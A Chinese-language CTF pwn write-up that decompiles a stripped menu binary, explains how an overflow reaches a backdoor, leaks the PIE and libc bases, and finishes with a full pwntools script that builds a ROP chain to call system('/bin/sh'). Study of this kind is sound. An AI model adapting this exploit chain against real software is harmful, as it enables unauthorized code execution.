

- [[#程序源码(程序是stripped的)|程序源码(程序是stripped的)]]
- [[#第一步|第一步]]
- [[#第二步|第二步]]
- [[#第三步：|第三步：]]
- [[#exp|exp]]






![Pasted image 20260923173258.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260923173258.png>)

![Pasted image 20260923173311.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260923173311.png>)

> [!TIP]
> 本地调试不会开....   所以直接开远程打的

先看保护机制，只开了pie

# 程序源码(程序是stripped的)

![Pasted image 20260923174032.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260923174032.png>)


```c++
int __fastcall main(int argc, const char **argv, const char **envp)
{
  int v4; // [rsp+Ch] [rbp-4h] BYREF

  inital();
  if ( !(unsigned int)memeset_dynamic_store(&qword_52A0) )
    return 1;
  puts("Welcome to the terminal of our company");
  puts("Please login first");
  if ( !(unsigned int)name_input(&qword_52A0) )
    return 1;
  printf("Welcome back, Dr. %s\n", (const char *)qword_52A0);
  while ( 1 )
  {
    while ( 1 )
    {
      while ( 1 )
      {
        menu();
        if ( !(unsigned int)int_input("Your choice: ", &v4) )
          return 0;
        if ( v4 != 4 )
          break;
        entrance(&qword_52A0);
      }
      if ( v4 <= 4 )
        break;
LABEL_18:
      puts("Invalid option.");
    }
    switch ( v4 )
    {
      case 3:
        return 0;
      case 1:
        edit_note(&qword_52A0);
        break;
      case 2:
        edit_name(&qword_52A0);
        break;
      default:
        goto LABEL_18;
    }
  }
}



__int64 __fastcall memeset_dynamic_store(__int64 a1)
{
  *(_QWORD *)a1 = &unk_5280;
  **(_BYTE **)a1 = 0;
  memset((void *)(a1 + 8), 0, 0x50uLL);
  *(_DWORD *)(a1 + 88) = 0;
  return 1LL;
}

__int64 __fastcall name_input(__int64 a1)
{
  printf("Enter your name: ");
  if ( !(unsigned int)safe_read(*(_QWORD *)a1, 0x11uLL) )
    return 0LL;
  *(_DWORD *)(a1 + 88) = 0;                     // 0x58
  return 1LL;
}



__int64 __fastcall int_input(const char *a1, _DWORD *a2)
{
  char *endptr; // [rsp+18h] [rbp-58h] BYREF
  char nptr[72]; // [rsp+20h] [rbp-50h] BYREF
  __int64 v5; // [rsp+68h] [rbp-8h]

  while ( 1 )
  {
    do
    {
      fputs(a1, stdout);
      if ( !(unsigned int)safe_read((__int64)nptr, 0x40uLL) )
        return 0LL;
    }
    while ( !nptr[0] );
    *__errno_location() = 0;
    v5 = strtol(nptr, &endptr, 10);
    while ( *endptr == 32 || *endptr == 9 )
      ++endptr;
    if ( endptr != nptr
      && !*endptr
      && *__errno_location() != 34
      && v5 > (__int64)0xFFFFFFFF7FFFFFFFLL
      && v5 < 0x80000000LL )
    {
      break;
    }
    puts("Invalid integer, please try again.");
  }
  *a2 = v5;
  return 1LL;
}



int menu()
{
  puts("1.Edit note");
  puts("2.Edit name");
  return puts("3.Exit");
}



__int64 __fastcall edit_note(__int64 a1)
{
  printf("Enter your note: ");
  return read_pack(0LL, a1 + 8, 80LL);
}


__int64 __fastcall entrance(__int64 a1)
{
  if ( !*(_DWORD *)(a1 + 88) )                  // 如果a1+0x58的位置是0的话
  {
    puts("[!] Access denied: you are not an administrator");
    exit(1);
  }
  printf("Welcome back, Admin %s\n", *(const char **)a1);
  return backdoor_f();
}



__int64 backdoor_f()
{
  __int64 result; // rax
  unsigned int v1; // [rsp+Ch] [rbp-4h] BYREF

  while ( 2 )
  {
    menu_0();
    result = int_input("Choose your option: ", &v1);
    if ( (_DWORD)result )
    {
      result = v1;
      switch ( v1 )
      {
        case 1u:
          create_task();
          continue;
        case 2u:
          delete_task();
          continue;
        case 3u:
          add_description();
          continue;
        case 4u:
          execute_task();
          continue;
        case 5u:
          return result;
        default:
          puts("Invalid option.");
          continue;
      }
    }
    break;
  }
  return result;
}



int menu_0()
{
  puts("1.Create task");
  puts("2.Delete task");
  puts("3.Add description");
  puts("4.Execute task");
  return puts("5.Exit");
}



int create_task()
{
  int result; // eax
  unsigned int v1; // [rsp+0h] [rbp-10h] BYREF
  int v2; // [rsp+4h] [rbp-Ch] BYREF
  __int64 (__fastcall *v3)(); // [rsp+8h] [rbp-8h]

  while ( 1 )
  {
    v3 = 0LL;
    puts("Choose a task to create:");
    puts("1.Show time");
    puts("2.Edit log");
    puts("3.Root task");
    result = int_input("Task type: ", &v2);
    if ( !result )
      return result;
    if ( v2 == 3 )
    {
      if ( dword_5270 )
      {
        v3 = return_input_num_and_root_input;
        goto LABEL_13;
      }
      puts("Permission denied, choose again.");
    }
    else
    {
      if ( v2 > 3 )
        goto LABEL_12;
      if ( v2 == 1 )
      {
        v3 = simple_puts;
LABEL_13:
        result = int_input("Save in slot (0-47): ", &v1);
        if ( !result )
          return result;
        if ( (unsigned int)judge(v1) )          // <=0x2F
        {
          if ( !*((_QWORD *)&unk_4090 + 12 * (int)v1) )// 如果unk_4090+12*用户输入的第几个区块没有内容
          {
            memset((char *)&unk_4040 + 96 * (int)v1, 0, 0x50uLL);
            *((_QWORD *)&unk_4090 + 12 * (int)v1) = v3;// 将这个位置赋值为函数的返回值
            dword_4098[24 * v1] = 0;
            return puts("Task created.");
          }
          puts("A task already exists in that slot.");
        }
        else
        {
          puts("Invalid task slot.");
        }
      }
      else
      {
        if ( v2 == 2 )
        {
          v3 = simple_read;
          goto LABEL_13;
        }
LABEL_12:
        puts("Invalid task type, choose again.");
      }
    }
  }
}



ssize_t return_input_num_and_root_input()
{
  char buf[64]; // [rsp+0h] [rbp-40h] BYREF

  puts("Root task input:");
  return read(0, buf, 0x300uLL);
}



int simple_puts()
{
  return puts("1145141919810");
}



ssize_t simple_read()
{
  puts("Input your log:");
  return read(0, &unk_5240, 0x20uLL);
}



int delete_task()
{
  int result; // eax
  unsigned int v1; // [rsp+Ch] [rbp-4h] BYREF

  result = int_input("Task slot to delete (0-47): ", &v1);
  if ( result )
  {
    if ( (unsigned int)judge(v1) )
    {
      if ( *((_QWORD *)&unk_4090 + 12 * (int)v1) )
      {
        memset((char *)&unk_4040 + 96 * (int)v1, 0, 0x50uLL);
        *((_QWORD *)&unk_4090 + 12 * (int)v1) = 0LL;
        dword_4098[24 * v1] = 0;
        return puts("Task deleted.");
      }
      else
      {
        return puts("No task exists in that slot.");
      }
    }
    else
    {
      return puts("Invalid task slot.");
    }
  }
  return result;
}



_BOOL8 __fastcall judge(unsigned int a1)
{
  return a1 <= 0x2F;
}



int add_description()
{
  int result; // eax
  signed int v1; // [rsp+Ch] [rbp-4h] BYREF

  result = int_input("Task slot to describe (0-47): ", &v1);
  if ( result )
  {
    if ( judge(v1) )
    {
      if ( *((_QWORD *)&unk_4090 + 12 * v1) )
      {
        puts("Input the task description:");
        return read_pack(0, (char *)&unk_4040 + 96 * v1, 80LL);
      }
      else
      {
        return puts("Create the task before adding a description.");
      }
    }
    else
    {
      return puts("Invalid task slot.");
    }
  }
  return result;
}



int execute_task()
{
  _DWORD *v0; // rax
  unsigned int v2; // [rsp+Ch] [rbp-4h] BYREF

  LODWORD(v0) = int_input("Task slot to execute (0-47): ", &v2);
  if ( (_DWORD)v0 )
  {
    if ( (unsigned int)judge(v2) )
    {
      if ( *((_QWORD *)&unk_4090 + 12 * (int)v2) )
      {
        if ( dword_4098[24 * v2] )
        {
          LODWORD(v0) = puts("Task is finished; please execute a new task.");
        }
        else
        {
          (*((void (**)(void))&unk_4090 + 12 * (int)v2))();
          v0 = dword_4098;
          dword_4098[24 * v2] = 1;
        }
      }
      else
      {
        LODWORD(v0) = puts("No task exists in that slot.");
      }
    }
    else
    {
      LODWORD(v0) = puts("Invalid task slot.");
    }
  }
  return (int)v0;
}



ssize_t sub_14DC()
{
  puts("Input your privileged log:");
  return read_pack(0, &unk_5240, 48LL);
}


int sub_1474()
{
  return printf("%p\n", sub_1474);
}
```


# 第一步

![Pasted image 20260923174126.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260923174126.png>)

先得想办法能进入backdoor_f函数，但是这个前提就是a1+0x58得不为空，也就是qword_52A0+0x58的地方不为空，

![Pasted image 20260923174224.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260923174224.png>)

结合这个函数，可以发现初始值是为0的，

![Pasted image 20260923174250.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260923174250.png>)

![Pasted image 20260923174255.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260923174255.png>)

观察到这个刚好可以覆盖，于是先覆盖，再输入4进入entrance函数


# 第二步

![Pasted image 20260923174353.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260923174353.png>)

主要有这四个函数，

![Pasted image 20260923174407.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260923174407.png>)

观察到这里会调用 0x4090 + 12 * v2 地址作为函数运行(execute_task)，所以可以想办法让这个地址等于system函数

![Pasted image 20260923174515.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260923174515.png>)

观察到 create_task 函数中，会把v3存储的地址赋值给这个位置，

![Pasted image 20260923174551.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260923174551.png>)

<img src="../content/binary/pwn新学习方案知识库/图片/Pasted image 20260923174559.png" width="679" alt="Pasted image 20260923174559.png" loading="lazy" decoding="async">

![Pasted image 20260923174610.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260923174610.png>)

观察到 v3 一共存在3个状态，

先试试simple_puts, 发现并没有按照这个函数的预期运行，后续根据打印出的地址判断出其实是这个函数：

![Pasted image 20260923174913.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260923174913.png>)

> [!IMPORTANT]
> 然后我们就破解了第一关：PIE

![Pasted image 20260923175244.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260923175244.png>)

![Pasted image 20260923175257.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260923175257.png>)

我们发现 add_description 中存在超长的写入，刚好当v1等于0的时候可以对4090进行覆盖，

![Pasted image 20260923175334.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260923175334.png>)

接着我们覆盖这个地址为
![Pasted image 20260923175355.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260923175355.png>)
> [!TIP]
> 这里不覆盖为return_input_num_and_root_input是因为这里覆盖后不能成功执行，所以用这个函数作为跳板

![Pasted image 20260923175441.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260923175441.png>)

这里刚好可以覆盖0x5270，从而通过检查，进入函数：

![Pasted image 20260923175506.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260923175506.png>)

# 第三步：

然后现在我们可以随心所欲的进行栈溢出了，

先泄露libc地址，再根据题目给的libc-2.27.so，拼凑出一个最终的getshell ROP链

然后成功 getshell ！






# exp

```python
from pwn import *

context.arch='amd64'
# context.arch='i386'
context.os='linux'
context.log_level='debug'

# p=process('./d')
e=ELF('./d')
# p=remote('172.21.45.114',51949)
p=remote('nc1.ctfplus.cn',18004)

libc=ELF('./libc-2.27.so')
p.recvuntil(b'Enter your name: ')
p.sendline(b'nak')
p.recvline()
p.sendline(b'1')
p.recvuntil(b'Enter your note: ')
p.sendline(cyclic(0x60))
p.recvuntil(b'Your choice: ')
p.sendline(b'4')

p.recvuntil(b'Choose your option: ')
p.sendline(b'1')
p.recvuntil(b'Task type: ')
p.sendline(b'1')
p.recvuntil(b'Save in slot (0-47): ')
p.sendline(b'47')

p.recvuntil(b'Choose your option: ')
p.sendline(b'3')
p.recvuntil(b'Task slot to describe (0-47): ')
p.sendline(b'47')
p.recvuntil(b'Input the task description:')
p.send(cyclic(0x80)+b'\x00')

addr=0x1474
p.recvuntil(b'Choose your option: ')
p.sendline(b'4')
p.recvuntil(b'Choose your option: ')
p.sendline(b'4')
p.recvuntil(b'Task slot to execute (0-47): ')
p.sendline(b'47')
leak=int(p.recvuntil(b'\n',drop=True),16)
pie=leak-addr
print('pie -> '+hex(pie))
e.address=pie

p.recvuntil(b'Choose your option: ')
p.sendline(b'2')
p.recvuntil(b'Task slot to delete (0-47): ')
p.sendline(b'47')


p.recvuntil(b'Choose your option: ')
p.sendline(b'1')
p.recvuntil(b'Task type: ')
p.sendline(b'1')
p.recvuntil(b'Save in slot (0-47): ')
p.sendline(b'0')

p.recvuntil(b'Choose your option: ')
p.sendline(b'3')
p.recvuntil(b'Task slot to describe (0-47): ')
p.sendline(b'0')
p.recvuntil(b'Input the task description:')
p.send(cyclic(0x50)+p64(pie+0x14DC))

p.recvuntil(b'Choose your option: ')
p.sendline(b'4')
p.recvuntil(b'Choose your option: ')
p.sendline(b'4')
p.recvuntil(b'Task slot to execute (0-47): ')
p.sendline(b'0')

p.recvuntil(b'Input your privileged log:')
payload=cyclic(0x48)
p.sendline(payload)

p.recvuntil(b'Choose your option: ')
p.sendline(b'1')
p.recvuntil(b'Task type: ')
p.sendline(b'3')
p.recvuntil(b'Save in slot (0-47): ')
p.sendline(b'1')

p.recvuntil(b'Choose your option: ')
p.sendline(b'4')
p.recvuntil(b'Task slot to execute (0-47): ')
p.sendline(b'1')

p.recvuntil(b'Root task input:')
rdi=0x0000000000001ce1+pie
payload=cyclic(0x40)+p64(0)+p64(rdi)+p64(e.got['puts'])+p64(e.plt['puts'])+p64(0x1533+pie)
p.sendline(payload)
p.recvline()
leak_libc=u64(p.recv(6).ljust(8,b'\x00'))
print('libc -> '+hex(leak_libc))
base=leak_libc-libc.symbols['puts']
print('base -> '+hex(base))

p.recvuntil(b'Root task input:')
binsh=next(libc.search(b'/bin/sh\x00'))+base
system=libc.symbols['system']+base
print('binsh -> '+hex(binsh))
print('system -> '+hex(system))
ret=0x00000000000010e6+pie
payload=cyclic(0x40)+p64(0)+p64(rdi)+p64(binsh)+p64(ret)+p64(system)
p.sendline(payload)

p.interactive()

```